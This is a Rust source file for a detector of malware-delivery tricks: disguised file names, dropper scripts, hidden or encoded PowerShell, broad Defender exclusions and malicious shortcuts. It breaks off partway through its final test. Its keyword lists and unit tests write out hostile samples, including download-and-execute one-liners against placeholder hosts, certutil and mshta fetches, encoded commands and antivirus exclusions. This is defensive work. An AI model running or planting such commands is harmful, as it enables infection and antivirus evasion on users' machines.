//! Built-in checks for how malware reaches people (ADR 0004, layer 3): scripts, shortcuts,
//! internet shortcuts and disguised names. None needs a rule pack.
//!
//! Every check here asks for a *combination* (download and run, hidden and run, a script host and
//! a web address), never one keyword, because ordinary admin scripts and shortcuts are common in
//! Downloads and on USB sticks. All findings are "suspicious": the user is asked, nothing is moved
//! on these alone, until the detection report shows them free of false positives (layer 5).

use crate::rules::Severity;
use crate::Finding;

/// Script types read as text.
const SCRIPT_EXT: &[&str] = &["js", "jse", "vbs", "vbe", "wsf", "wsh", "hta", "ps1", "psm1", "bat", "cmd"];
/// Extensions that run code when opened.
const RUNS_EXT: &[&str] = &[
    "exe", "scr", "com", "pif", "cpl", "bat", "cmd", "js", "jse", "vbs", "vbe", "wsf", "hta", "msi", "lnk", "ps1", "jar",
];
/// Extensions people expect to be documents or media.
const LOOKS_SAFE_EXT: &[&str] = &[
    "pdf", "doc", "docx", "xls", "xlsx", "ppt", "pptx", "txt", "rtf", "jpg", "jpeg", "png", "gif", "mp3", "mp4", "zip", "rar",
];
/// Programs that run scripts or commands for a shortcut or a script.
const SCRIPT_HOSTS: &[&str] = &[
    "powershell", "pwsh", "cmd.exe", "mshta", "wscript", "cscript", "rundll32", "regsvr32", "certutil", "bitsadmin", "msiexec",
    "forfiles", "conhost", "curl.exe",
];
/// How scripts fetch something from the internet.
const DOWNLOADS: &[&str] = &[
    "downloadstring", "downloadfile", "downloaddata", "invoke-webrequest", "invoke-restmethod", "iwr ", "start-bitstransfer",
    "bitsadmin", "-urlcache", "msxml2.xmlhttp", "msxml2.serverxmlhttp", "winhttp.winhttprequest", "microsoft.xmlhttp",
    "net.webclient", "urldownloadtofile", "adodb.stream", "curl ", "curl.exe", "wget ",
];
/// How scripts start something else.
const RUNS: &[&str] = &[
    "wscript.shell", "shell.application", "shellexecute", "start-process", "invoke-expression", "iex(", "iex ", "| iex", "|iex",
    "mshta", "rundll32", "regsvr32", "cmd /c", "cmd.exe /c", ".exec(", "eval(", "execute(", "executeglobal", "-encodedcommand",
    "-enc ", "-e ", "start \"\"", "start /b",
];

pub(crate) fn finding(rule: &str, family: &str, vi: &str, en: &str) -> Finding {
    Finding {
        rule: rule.into(),
        family: family.into(),
        severity: Severity::Suspicious,
        message_vi: vi.into(),
        message_en: Some(en.into()),
        auto_quarantine: false,
    }
}

fn ext_of(name: &str) -> String {
    name.rsplit_once('.').map(|(_, e)| e.trim().to_ascii_lowercase()).unwrap_or_default()
}

fn has_web_address(s: &str) -> bool {
    s.contains("http://") || s.contains("https://") || s.contains("ftp://")
}

/// Disguised names: a document extension right before a program extension (`baocao.pdf.exe`,
/// also with spaces in between), and the right-to-left override that flips how a name reads.
pub fn name_findings(name: &str) -> Vec<Finding> {
    let mut out = Vec::new();
    if name.chars().any(|c| matches!(c, '\u{202E}' | '\u{202D}' | '\u{202B}' | '\u{2067}' | '\u{2068}')) {
        out.push(finding(
            "builtin.name_rtl_trick",
            "disguise",
            "Tên tệp có ký tự đảo chiều để giả làm tài liệu: đây là chương trình, đừng mở.",
            "The file name uses a right-to-left character to look like a document: it is a program, do not open it.",
        ));
    }
    let lower = name.to_ascii_lowercase();
    let mut parts = lower.rsplit('.');
    let last = parts.next().unwrap_or("").trim();
    let before = parts.next().map(str::trim).unwrap_or("");
    let more = parts.next().is_some(); // at least name.doc.exe
    if more && RUNS_EXT.contains(&last) && LOOKS_SAFE_EXT.contains(&before) {
        out.push(finding(
            "builtin.name_double_extension",
            "disguise",
            "Tên tệp giả làm tài liệu nhưng thật ra là chương trình (đuôi kép): đừng mở.",
            "The file name pretends to be a document but it is a program (double extension): do not open it.",
        ));
    }
    out
}

/// Script files (by extension): fetching something and running it, or hiding code and running it.
pub fn script_findings(name: &str, bytes: &[u8]) -> Vec<Finding> {
    let ext = ext_of(name);
    if !SCRIPT_EXT.contains(&ext.as_str()) {
        return Vec::new();
    }
    let head = &bytes[..bytes.len().min(2 * 1024 * 1024)];
    let text = decode_text(head).to_ascii_lowercase();
    let runs = RUNS.iter().any(|k| text.contains(k));
    if !runs {
        return Vec::new();
    }
    let mut out = Vec::new();
    let downloads = has_web_address(&text) && DOWNLOADS.iter().any(|k| text.contains(k));
    // Installers and admin modules also download and run things (PowerShellGet, Windows' own
    // slmgr.vbs, CI image helpers were the false positives on the clean corpus). They are large
    // libraries of functions; droppers are short and do one thing. So a download-and-run finding
    // also needs one strong sign, and is skipped for big function libraries.
    let library = text.matches("function ").count() + text.matches("\nsub ").count() + text.matches("\nprivate sub ").count() >= 10
        || bytes.len() > 1024 * 1024;
    if downloads && !library && strong_download_sign(&text) {
        out.push(finding(
            "builtin.script_download_run",
            "script",
            "Script tải chương trình từ Internet rồi chạy: cách mã độc hay dùng để cài vào máy.",
            "The script downloads a program from the internet and runs it: a common way malware installs itself.",
        ));
    } else if obfuscated(&text) {
        out.push(finding(
            "builtin.script_obfuscated_run",
            "script",
            "Script giấu mã rồi chạy: tệp bình thường không cần làm vậy.",
            "The script hides its code and then runs it: ordinary files have no reason to.",
        ));
    }
    out
}

/// Checks that do not need a "runs something" word: what the 22/12 measurement showed slipping
/// past `script_findings` (docs/detection). Each is one shape droppers have; where admin scripts
/// use the same command, the form they use is left out (the tests list them).
pub fn script_shape_findings(name: &str, bytes: &[u8]) -> Vec<Finding> {
    let ext = ext_of(name);
    if !SCRIPT_EXT.contains(&ext.as_str()) {
        return Vec::new();
    }
    let head = &bytes[..bytes.len().min(2 * 1024 * 1024)];
    let text = decode_text(head).to_ascii_lowercase();
    let library = text.matches("function ").count() + text.matches("\nsub ").count() + text.matches("\nprivate sub ").count() >= 10
        || bytes.len() > 1024 * 1024;
    let has = |k: &str| text.contains(k);
    let any = |ks: &[&str]| ks.iter().any(|k| text.contains(k));
    let wsh = matches!(ext.as_str(), "js" | "jse" | "vbs" | "vbe" | "wsf" | "wsh" | "hta");
    let mut out = Vec::new();

    // Fetches a file over HTTP and writes it to disk: the job of a downloader, whatever runs it later.
    let http = any(&["msxml2.xmlhttp", "msxml2.serverxmlhttp", "winhttp.winhttprequest", "microsoft.xmlhttp"]);
    let writes = (has("adodb.stream") && has("savetofile")) || (any(&["createtextfile", "opentextfile"]) && any(&["responsetext", "responsebody"]));
    if wsh && http && writes && has_web_address(&text) && !library {
        out.push(finding(
            "builtin.script_download_save",
            "script",
            "Script tải tệp từ Internet về máy: cách mã độc tải phần chính của nó.",
            "The script downloads a file from the internet onto the computer: how malware fetches its main part.",
        ));
    }

    // Windows Script Host code assembled from character codes or one huge string before it runs.
    // In JavaScript, getObject and createObject are ordinary method names (storage clients, Babel).
    // Linters and compilers list ActiveXObject among the known globals without ever calling it.
    let host_objects = any(&["activexobject(", "activexobject\"]", "activexobject']", "wscript."]) || (ext != "js" && any(&["getobject(", "createobject("]));
    // Office macros and admin scripts write quotes, tabs and line breaks as Chr(34), Chr(9), Chr(13):
    // only other characters count as spelled-out code.
    let chars = text.match_indices("chr(").chain(text.match_indices("chrw(")).filter(|&(i, m)| {
        let arg = text[i + m.len()..].split(')').next().unwrap_or("").trim();
        !matches!(arg, "34" | "39" | "9" | "10" | "13" | "32" | "0")
    });
    let decodes = text.matches("fromcharcode").count() >= 5
        || chars.count() >= 20
        || text.matches("\\x").count() + text.matches("\\u00").count() >= 50;
    let evals = any(&["eval(", "execute(", "execute ", "executeglobal", "new function(", "[\"eval\"]", ".run(", ".exec("]);
    let longest = text.split(|c: char| c.is_whitespace() || matches!(c, '"' | '\'' | ';' | '(' | ')' | ',')).map(str::len).max().unwrap_or(0);
    // A saved web page's libraries fall back to ActiveXObject for old Internet Explorer and carry
    // long tables of escapes; Windows Script Host has no document or window.
    let web_page = ext == "js" && !has("wscript.") && any(&["document.", "window.", "navigator."]);
    if wsh && host_objects && !web_page && ((decodes && evals) || (longest >= 5_000 && evals)) && out.is_empty() {
        out.push(finding(
            "builtin.script_hidden_host_code",
            "script",
            "Script của Windows Script Host ghép mã từ ký tự rồi chạy: cách giấu mã độc khỏi trình kiểm tra.",
            "A Windows Script Host script builds its code from character codes and runs it: a way to hide malware from scanners.",
        ));
    }

    // PowerShell loading a .NET program from bytes it decoded or downloaded. Loading a file's bytes
    // (ReadAllBytes) is what installers such as Chocolatey do so the file is not locked.
    let loads = any(&["reflection.assembly]::load", "assembly]::load(", "[system.reflection.assembly]::load", "::load([convert]"]);
    if loads && !library && any(&["frombase64string", "downloaddata", "net.webclient", "invoke-webrequest"]) {
        out.push(finding(
            "builtin.script_memory_load",
            "script",
            "Script nạp một chương trình thẳng vào bộ nhớ, không qua tệp: cách mã độc né phần mềm diệt virus.",
            "The script loads a program straight into memory, never as a file: how malware avoids antivirus.",
        ));
    }

    // Telling Windows Defender to look away from where malware lands. IT staff exclude a database
    // folder or one program; nobody honest excludes temp, AppData, Public or a whole drive.
    if !library && text.lines().any(broad_defender_exclusion) {
        out.push(finding(
            "builtin.script_defender_exclusion",
            "script",
            "Script bảo Windows Defender bỏ qua nơi mã độc hay nằm (thư mục tạm, AppData, Public hoặc cả ổ đĩa): dấu hiệu mã độc chuẩn bị cài.",
            "The script tells Windows Defender to skip a place where malware lands (temp, AppData, Public or a whole drive): a sign of malware preparing to install.",
        ));
    }

    // Batch files that start hidden or encoded PowerShell, or abuse certutil and mshta to fetch code.
    if matches!(ext.as_str(), "bat" | "cmd") && !library {
        let line = |f: &dyn Fn(&str) -> bool| text.lines().any(f);
        let hidden_ps = line(&|l| l.contains("powershell") && hidden_powershell(l));
        let certutil = line(&|l| l.contains("certutil") && (l.contains("-decode") || (l.contains("-urlcache") && has_web_address(l))));
        // `mshta vbscript:...ShellExecute(...,"runas",...)` is how batch files ask for administrator rights.
        let mshta = line(&|l| l.contains("mshta") && !l.contains("runas") && (has_web_address(l) || l.contains("vbscript:") || l.contains("javascript:")));
        if hidden_ps || certutil || mshta {
            out.push(finding(
                "builtin.script_batch_launcher",
                "script",
                "Tệp lệnh chạy PowerShell ẩn, hoặc dùng certutil/mshta để lấy mã: cách mã độc khởi động.",
                "The batch file starts hidden PowerShell, or uses certutil or mshta to fetch code: how malware starts.",
            ));
        }
    }
    out
}

/// One line that adds a Defender exclusion for a place any program can write to, a whole drive, or
/// every program or script by extension.
fn broad_defender_exclusion(line: &str) -> bool {
    let Some(at) = line.find("add-mppreference") else { return false };
    let args = &line[at..];
    if args.contains("-exclusionextension") {
        return RUNS_EXT.iter().any(|e| args.split(|c: char| !c.is_ascii_alphanumeric()).any(|w| w == *e));
    }
    if !args.contains("-exclusionpath") && !args.contains("-exclusionprocess") {
        return false;
    }
    let places = ["%temp%", "%tmp%", "$env:temp", "$env:tmp", "\\temp", "%appdata%", "$env:appdata", "%localappdata%", "$env:localappdata", "\\appdata\\", "\\users\\public", "%public%", "$env:public"];
    if places.iter().any(|p| args.contains(p)) {
        return true;
    }
    // A bare drive, a home folder or all of ProgramData: nothing named after it.
    args.split([' ', '\'', '"', ',', '(', ')', ';', '@']).any(|w| {
        let w = w.trim_end_matches(['\\', '*']);
        matches!(w, "%systemdrive%" | "$env:systemdrive" | "%userprofile%" | "$env:userprofile" | "%programdata%" | "$env:programdata" | "c:\\programdata" | "c:\\users")
            || (w.len() == 2 && w.ends_with(':') && w.as_bytes()[0].is_ascii_alphabetic())
    })
}

/// A command an installer runs. Setup programs start hidden PowerShell with a script file, change
/// the firewall and open a web page at the end; none of that counts. Code that is encoded on the
/// line, or fetched from the web and run, does.
pub(crate) fn installer_command(line: &str) -> Vec<Finding> {
    let l = line.to_ascii_lowercase();
    let encoded = l.contains("powershell") && {
        let words: Vec<&str> = l.split_whitespace().map(|w| w.trim_matches(['"', '\''])).collect();
        encoded_command(&words)
    };
    let fetches = has_web_address(&l) && DOWNLOADS.iter().any(|k| l.contains(k)) && strong_download_sign(&l) && (RUNS.iter().any(|k| l.contains(k)) || l.contains("msiexec"));
    let mshta = l.contains("mshta") && has_web_address(&l);
    if !(encoded || fetches || mshta) {
        return Vec::new();
    }
    vec![finding(
        "builtin.installer_fetches_code",
        "script",
        "Lệnh này lấy mã từ Internet hoặc chạy mã bị giấu: trình cài đặt bình thường không cần làm vậy.",
        "The command fetches code from the internet or runs code that is hidden: an ordinary installer has no need to.",
    )]
}

/// `-enc` and its short forms followed by base64.
fn encoded_command(words: &[&str]) -> bool {
    words.windows(2).any(|w| {
        matches!(w[0], "-e" | "-ec" | "-enc" | "-encodedcommand" | "/enc" | "/e")
            && w[1].len() >= 16
            && w[1].bytes().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'='))
    })
}

/// One batch line that starts PowerShell out of sight with the code on the line itself, or with it
/// encoded. A hidden window with `-File` is how scheduled admin scripts run.
fn hidden_powershell(line: &str) -> bool {
    let words: Vec<&str> = line.split_whitespace().map(|w| w.trim_matches(['"', '\''])).collect();
    let encoded = encoded_command(&words);
    let hidden = words.windows(2).any(|w| w[1].starts_with("hidden") && ["-w", "-win", "-windowstyle", "/w"].contains(&w[0]));
    let from_file = words.iter().any(|w| matches!(*w, "-file" | "-f" | "/file"));
    encoded || (hidden && !from_file)
}

/// What separates a dropper from an installer script: it runs what it fetched without saving it
/// (IEX / eval of the response), fetches from a bare IP address, fetches a program file directly,
/// or drops into a temp or public folder and starts it there, or hides its window.
fn strong_download_sign(text: &str) -> bool {
    let runs_fetched = (text.contains("downloadstring") || text.contains("responsetext") || text.contains("invoke-restmethod") || text.contains("irm "))
        && ["iex", "invoke-expression", "eval(", "execute(", "executeglobal"].iter().any(|k| text.contains(k));
    let bare_ip = text.match_indices("http").any(|(i, _)| {
        let rest = &text[i..];
        let host = rest.split("://").nth(1).unwrap_or("").split(['/', ':', '"', '\'', ' ', ')']).next().unwrap_or("");
        host.split('.').count() == 4 && host.split('.').all(|p| !p.is_empty() && p.len() <= 3 && p.bytes().all(|b| b.is_ascii_digit()))
    });
    let program_url = text.match_indices("http").any(|(i, _)| {
        let url = text[i..].split(['"', '\'', ' ', ')', '\n', '\r', '<']).next().unwrap_or("");
        ["exe", "scr", "dll", "hta", "vbs", "js", "ps1", "bat", "cmd", "msi", "jar"].iter().any(|e| url.ends_with(&format!(".{e}")))
    });
    let drops = ["%temp%", "$env:temp", "%appdata%", "$env:appdata", "\\users\\public", "%public%", "getspecialfolder(2)", "c:\\programdata"].iter().any(|k| text.contains(k));
    let hidden = ["-w hidden", "-windowstyle hidden", ", 0, false", ",0,false", ", 0)", ",0)"].iter().any(|k| text.contains(k));
    runs_fetched || bare_ip || program_url || drops || hidden
}

/// Hidden code: a long base64 run with a decoder, or code assembled from hundreds of characters.
fn obfuscated(text: &str) -> bool {
    let decoder = ["frombase64string", "atob(", "-encodedcommand", "base64decode", "certutil -decode"].iter().any(|k| text.contains(k))
        || text.contains("-enc ");
    let mut run = 0usize;
    let mut longest = 0usize;
    for b in text.bytes() {
        if b.is_ascii_alphanumeric() || b == b'+' || b == b'/' || b == b'=' {
            run += 1;
            longest = longest.max(run);
        } else {
            run = 0;
        }
    }
    let char_codes = text.matches("chr(").count() + text.matches("chrw(").count() >= 80 || text.matches("fromcharcode").count() >= 20;
    (decoder && longest >= 400) || char_codes
}

/// Text as a script engine would read it: UTF-16 (with a byte-order mark) or bytes as Latin-1.
fn decode_text(b: &[u8]) -> String {
    let utf16 = |rest: &[u8], le: bool| {
        let units: Vec<u16> = rest.as_chunks::<2>().0.iter().map(|c| if le { u16::from_le_bytes(*c) } else { u16::from_be_bytes(*c) }).collect();
        String::from_utf16_lossy(&units)
    };
    if let Some(rest) = b.strip_prefix(&[0xFF, 0xFE]) {
        return utf16(rest, true);
    }
    if let Some(rest) = b.strip_prefix(&[0xFE, 0xFF]) {
        return utf16(rest, false);
    }
    b.iter().map(|&c| c as char).collect()
}

/// Internet shortcuts (.url) that open a program from a network share or another computer.
pub fn url_findings(name: &str, bytes: &[u8]) -> Vec<Finding> {
    if ext_of(name) != "url" {
        return Vec::new();
    }
    let text = decode_text(&bytes[..bytes.len().min(64 * 1024)]).to_ascii_lowercase();
    let Some(url) = text.lines().find_map(|l| l.trim().strip_prefix("url=")) else { return Vec::new() };
    let url = url.trim();
    let remote_place = url.starts_with("file://") || url.starts_with("\\\\") || url.starts_with("search-ms:") || url.starts_with("smb:");
    let program = RUNS_EXT.iter().any(|e| url.trim_end_matches(['/', '"']).ends_with(&format!(".{e}")));
    if (remote_place && (program || url.starts_with("search-ms:"))) || (url.starts_with("http") && program && url.contains("webdav")) {
        return vec![finding(
            "builtin.url_remote_program",
            "shortcut",
            "Lối tắt Internet mở một chương trình từ máy khác: cách mã độc hay dùng để chạy.",
            "This internet shortcut opens a program from another computer: a common way to start malware.",
        )];
    }
    Vec::new()
}

// ---- Windows shortcuts (.lnk), [MS-SHLLINK] ----

const LNK_CLSID: [u8; 16] = [0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46];

/// What a shortcut runs: the target as far as it can be read, and its arguments.
#[derive(Debug, Default, PartialEq, Eq)]
pub struct Lnk {
    pub target: String,
    pub arguments: String,
}

/// Reads a .lnk file (whatever its name): the target path (from LinkInfo, the relative path and
/// the names in the ID list) and the command-line arguments. `None` if it is not a shell link.
pub fn parse_lnk(b: &[u8]) -> Option<Lnk> {
    if b.len() < 76 || b[0..4] != [0x4C, 0, 0, 0] || b[4..20] != LNK_CLSID {
        return None;
    }
    let u16_at = |p: usize| b.get(p..p + 2).map(|s| u16::from_le_bytes([s[0], s[1]]) as usize);
    let u32_at = |p: usize| b.get(p..p + 4).map(|s| u32::from_le_bytes([s[0], s[1], s[2], s[3]]) as usize);
    let flags = u32_at(0x14)?;
    let unicode = flags & 0x80 != 0;
    let mut pos = 76usize;
    let mut target = String::new();
    if flags & 0x01 != 0 {
        let size = u16_at(pos)?;
        let idlist = b.get(pos + 2..pos + 2 + size)?;
        target.push_str(&printable_runs(idlist));
        pos += 2 + size;
    }
    if flags & 0x02 != 0 {
        let size = u32_at(pos)?;
        let info = b.get(pos..pos + size)?;
        if info.len() >= 28 && u32_at(pos + 8)? & 1 != 0 {
            let off = u32_at(pos + 16)?;
            if let Some(s) = info.get(off..) {
                let end = s.iter().position(|&c| c == 0).unwrap_or(s.len());
                target.push(' ');
                target.push_str(&s[..end].iter().map(|&c| c as char).collect::<String>());
            }
        }
        pos += size;
    }
    let mut strings = Vec::new();
    for bit in [0x04, 0x08, 0x10, 0x20, 0x40] {
        if flags & bit == 0 {
            strings.push(String::new());
            continue;
        }
        let count = u16_at(pos)?;
        pos += 2;
        let s = if unicode {
            let raw = b.get(pos..pos + count * 2)?;
            pos += count * 2;
            String::from_utf16_lossy(&raw.as_chunks::<2>().0.iter().map(|c| u16::from_le_bytes(*c)).collect::<Vec<_>>())
        } else {
            let raw = b.get(pos..pos + count)?;
            pos += count;
            raw.iter().map(|&c| c as char).collect()
        };
        strings.push(s);
    }
    // NAME, RELATIVE_PATH, WORKING_DIR, ARGUMENTS, ICON_LOCATION
    target.push(' ');
    target.push_str(&strings[1]);
    Some(Lnk { target: target.trim().to_string(), arguments: strings[3].clone() })
}

/// ASCII and UTF-16LE runs of 4+ printable characters: the names an ID list carries.
fn printable_runs(b: &[u8]) -> String {
    let mut out = String::new();
    let mut cur = String::new();
    let flush = |cur: &mut String, out: &mut String| {
        if cur.len() >= 4 {
            out.push_str(cur);
            out.push(' ');
        }
        cur.clear();
    };
    for &c in b {
        if (0x20..0x7F).contains(&c) {
            cur.push(c as char);
        } else {
            flush(&mut cur, &mut out);
        }
    }
    flush(&mut cur, &mut out);
    for c in b.as_chunks::<2>().0 {
        let u = u16::from_le_bytes(*c);
        if (0x20..0x7F).contains(&u) {
            cur.push(u as u8 as char);
        } else {
            flush(&mut cur, &mut out);
        }
    }
    flush(&mut cur, &mut out);
    out
}

/// A shortcut that starts a script host with a web address, hidden or encoded commands, or a very
/// long command line: how USB worms and phishing shortcuts start their payload.
pub fn lnk_findings(bytes: &[u8]) -> Vec<Finding> {
    let Some(l) = parse_lnk(bytes) else { return Vec::new() };
    let target = l.target.to_ascii_lowercase();
    let args = l.arguments.to_ascii_lowercase();
    let host = SCRIPT_HOSTS.iter().any(|h| target.contains(h) || args.starts_with(h));
    if !host {
        return Vec::new();
    }
    let sneaky = has_web_address(&args)
        || ["-enc", "-encodedcommand", "-w hidden", "-windowstyle hidden", "-nop", "frombase64string", "iex", "invoke-expression", "downloadstring"]
            .iter()
            .any(|k| args.contains(k))
        || args.contains("javascript:")
        || args.contains("vbscript:")
        || args.len() > 400
        || (args.contains("start ") && args.contains(".exe") && args.contains("&"));
    if !sneaky {
        return Vec::new();
    }
    vec![finding(
        "builtin.lnk_runs_script",
        "shortcut",
        "Lối tắt này chạy lệnh ẩn (PowerShell, cmd, mshta…) thay vì mở tệp: cách sâu USB và tệp lừa đảo hay dùng.",
        "This shortcut runs a hidden command (PowerShell, cmd, mshta…) instead of opening a file: a trick USB worms and phishing files use.",
    )]
}

#[cfg(test)]
pub(crate) mod tests {
    use super::*;

    fn rules(v: Vec<Finding>) -> Vec<String> {
        v.into_iter().map(|f| f.rule).collect()
    }

    #[test]
    fn disguised_names() {
        assert_eq!(rules(name_findings("Bao cao quy 3.pdf.exe")), ["builtin.name_double_extension"]);
        assert_eq!(rules(name_findings("hoadon.docx      .scr")), ["builtin.name_double_extension"]);
        assert_eq!(rules(name_findings("anh\u{202E}gpj.exe")), ["builtin.name_rtl_trick"]);
        for ok in ["setup.exe", "jquery.min.js", "bao-cao.v2.docx", "tai-lieu.pdf", "archive.tar.gz", "photo.jpg.txt"] {
            assert!(name_findings(ok).is_empty(), "{ok}");
        }
    }

    #[test]
    fn scripts_need_download_and_run_or_hidden_code_and_run() {
        let dropper = br#"var x=new ActiveXObject("MSXML2.XMLHTTP");x.open("GET","http://203.0.113.9/a.exe");var s=WScript.CreateObject("WScript.Shell");s.Run("a.exe");"#;
        assert_eq!(rules(script_findings("hoadon.js", dropper)), ["builtin.script_download_run"]);
        let ps = b"IEX (New-Object Net.WebClient).DownloadString('https://x.example/p.ps1')";
        assert_eq!(rules(script_findings("a.ps1", ps)), ["builtin.script_download_run"]);
        let blob = format!("$s=[Convert]::FromBase64String('{}'); iex ([Text.Encoding]::UTF8.GetString($s))", "QUJD".repeat(200));
        assert_eq!(rules(script_findings("b.ps1", blob.as_bytes())), ["builtin.script_obfuscated_run"]);
        // Ordinary scripts: a backup batch file, a page script, a module that only downloads.
        let backup = b"@echo off\r\nxcopy C:\\Data D:\\Backup /E /Y\r\nstart \"\" notepad log.txt\r\n";
        assert!(script_findings("backup.bat", backup).is_empty());
        let page = b"document.getElementById('x').addEventListener('click', () => fetch('https://api.example/v1'))";
        assert!(script_findings("app.js", page).is_empty());
        let update = b"Invoke-WebRequest https://example.org/data.csv -OutFile data.csv";
        assert!(script_findings("update.ps1", update).is_empty(), "downloads but runs nothing");
        assert!(script_findings("notes.txt", dropper).is_empty(), "not a script type");
    }

    pub(crate) fn lnk(flags: u32, relative: &str, args: &str) -> Vec<u8> {
        let mut b = vec![0x4C, 0, 0, 0];
        b.extend(LNK_CLSID);
        b.extend((flags | 0x80).to_le_bytes());
        b.resize(76, 0);
        let mut put = |s: &str| {
            let u: Vec<u16> = s.encode_utf16().collect();
            b.extend((u.len() as u16).to_le_bytes());
            for c in u {
                b.extend(c.to_le_bytes());
            }
        };
        put(relative); // RELATIVE_PATH (0x08)
        put(args); // ARGUMENTS (0x20)
        b
    }

    #[test]
    fn installers_and_admin_libraries_are_not_droppers() {
        // A module of many functions that downloads a package and starts its installer.
        let mut lib = String::from("Set-StrictMode -Version 3\n");
        for i in 0..12 {
            lib.push_str(&format!("function Step{i} {{ param($Url) Write-Host $Url }}\n"));
        }
        lib.push_str("Invoke-WebRequest -Uri https://download.example.org/tool/setup.exe -OutFile $env:TEMP\\setup.exe\nStart-Process $env:TEMP\\setup.exe -Wait\n");
        assert!(script_findings("InstallHelpers.ps1", lib.as_bytes()).is_empty());
        // A short script with download and run but no strong sign (a named https host, saved under
        // the user's own folder, started visibly).
        let tool = b"Invoke-WebRequest https://example.org/report.csv -OutFile report.csv; Start-Process notepad report.csv";
        assert!(script_findings("lay-bao-cao.ps1", tool).is_empty());
        // The same short shape fetching from a bare IP address is a dropper.
        let ip = b"Invoke-WebRequest http://203.0.113.9/r -OutFile r.exe; Start-Process r.exe";
        assert_eq!(rules(script_findings("r.ps1", ip)), ["builtin.script_download_run"]);
    }

    fn shape_rules(name: &str, text: &str) -> Vec<String> {
        rules(script_shape_findings(name, text.as_bytes()))
    }

    #[test]
    fn downloaders_that_save_what_they_fetch() {
        let hta = r#"<script language="VBScript">Set x = CreateObject("MSXML2.XMLHTTP") : x.Open "GET", "https://cdn.example.invalid/a.txt", False : x.Send
Set s = CreateObject("ADODB.Stream") : s.Open : s.Type = 1 : s.Write x.ResponseBody : s.SaveToFile "C:\Users\Public\a.txt", 2</script>"#;
        assert_eq!(shape_rules("thong-bao.hta", hta), ["builtin.script_download_save"]);
        // The same words in a PowerShell module or a text file are not a WSH downloader.
        assert!(shape_rules("notes.txt", hta).is_empty());
    }

    #[test]
    fn host_scripts_that_build_their_code() {
        let js = "var w = new ActiveXObject('WScript.Shell'); var c = String.fromCharCode(112,111) + String.fromCharCode(119) + String.fromCharCode(101) + String.fromCharCode(114) + String.fromCharCode(115); w.Run(c, 0);";
        assert_eq!(shape_rules("invoice.js", js), ["builtin.script_hidden_host_code"]);
        let vbs = format!("Set o = CreateObject(\"WScript.Shell\")\nExecute {}", (0..25).map(|i| format!("Chr({})", 65 + i)).collect::<Vec<_>>().join(" & "));
        assert_eq!(shape_rules("a.vbs", &vbs), ["builtin.script_hidden_host_code"]);
        // An admin script that writes quotes and line breaks as character codes.
        let admin = format!("Set o = CreateObject(\"WScript.Shell\")\no.Run {}", "Chr(34) & p & Chr(34) & Chr(13) & Chr(10) & ".repeat(10));
        assert!(shape_rules("in-an.vbs", &admin).is_empty());
        // An old web library: ActiveXObject for Internet Explorer, a table of escapes, regular expressions.
        let old = format!("window.x = new ActiveXObject('Microsoft.XMLHTTP'); var t = '{}'; re.exec(t);", "\\u00e0".repeat(60));
        assert!(shape_rules("jquery.js", &old).is_empty());
        // A bundled storage client: getObject is a method here, not Windows Script Host.
        let client = format!("await bucket.getObject(key); var t = '{}'; re.exec(t);", "\\u00e0".repeat(60));
        assert!(shape_rules("worker.js", &client).is_empty());
        // Web JavaScript with character codes but no Windows Script Host objects.
        let web = "var s = String.fromCharCode(1)+String.fromCharCode(2)+String.fromCharCode(3)+String.fromCharCode(4)+String.fromCharCode(5); eval(s);";
        assert!(shape_rules("lib.js", web).is_empty());
    }

    #[test]
    fn powershell_memory_loads_and_defender_exclusions() {
        let ps = "$b = [Convert]::FromBase64String($d); [System.Reflection.Assembly]::Load($b).EntryPoint.Invoke($null, $null)";
        assert_eq!(shape_rules("a.ps1", ps), ["builtin.script_memory_load"]);
        let ex = "Add-MpPreference -ExclusionPath $env:APPDATA";
        assert_eq!(shape_rules("setup.ps1", ex), ["builtin.script_defender_exclusion"]);
        for bad in ["Add-MpPreference -ExclusionPath 'C:\\'", "add-mppreference -exclusionpath \"C:\\Users\\Public\\x\"", "Add-MpPreference -ExclusionExtension '.exe'", "powershell Add-MpPreference -ExclusionProcess $env:TEMP\\a.exe"] {
            assert_eq!(shape_rules("setup.ps1", bad), ["builtin.script_defender_exclusion"], "{bad}");
        }
        // What IT staff write: one program's folder, a database, a build folder.
        for ok in [
            "Get-MpPreference | Select ExclusionPath",
            "Add-MpPreference -ExclusionPath 'D:\\MISA\\Data'",
            "Add-MpPreference -ExclusionPath \"C:\\Program Files\\Microsoft SQL Server\\MSSQL16\"",
            "Add-MpPreference -ExclusionExtension mdf, ldf",
            "Add-MpPreference -ExclusionProcess 'C:\\Program Files\\nodejs\\node.exe'",
        ] {
            assert!(shape_rules("a.ps1", ok).is_empty(), "{ok}");
        }
        let choco = "$bytes = [System.IO.File]::ReadAllBytes($dll); [System.Reflection.Assembly]::Load($bytes)";
        assert!(shape_rules("chocolateyInstall.ps1", choco).is_empty());
    }

    #[test]
    fn batch_launchers() {
        assert_eq!(shape_rules("run.bat", "@echo off\r\npowershell -w hidden -c \"iwr x\""), ["builtin.script_batch_launcher"]);
        assert_eq!(shape_rules("a.cmd", "certutil -urlcache -split -f http://x.invalid/a a.exe"), ["builtin.script_batch_launcher"]);
        assert_eq!(shape_rules("a.bat", "mshta vbscript:Execute(\"x\")"), ["builtin.script_batch_launcher"]);
        assert_eq!(shape_rules("b.bat", "powershell -nop -enc SQBFAFgAIAAoAE4AZQB3AC0A"), ["builtin.script_batch_launcher"]);
        for ok in [
            "@echo off\r\npowershell -NoProfile -File build.ps1\r\ncertutil -hashfile out.zip SHA256",
            "powershell -WindowStyle Hidden -ExecutionPolicy Bypass -File C:\\IT\\sao-luu.ps1",
            "powershell -c \"Get-Date\"\r\nnode -e \"console.log(1)\"\r\nxcopy a b /e /y",
            "certutil -urlcache * delete",
            "%1 mshta vbscript:CreateObject(\"Shell.Application\").ShellExecute(\"cmd.exe\",\"/c %~s0 ::\",\"\",\"runas\",1)(window.close)&&exit",
        ] {
            assert!(shape_rules("a.bat", ok).is_empty(), "{ok}");
        }
    }

    #[test]
    fn shortcuts_that_run_hidden_commands() {
        let worm = lnk(0x08 | 0x20, "..\\..\\..\\Windows\\System32\\cmd.exe", "/c start wscript /e:vbs \"_\\x.dat\" & start explorer \"Tai lieu\"");
        let parsed = parse_lnk(&worm).unwrap();
        assert!(parsed.target.to_ascii_lowercase().contains("cmd.exe"));
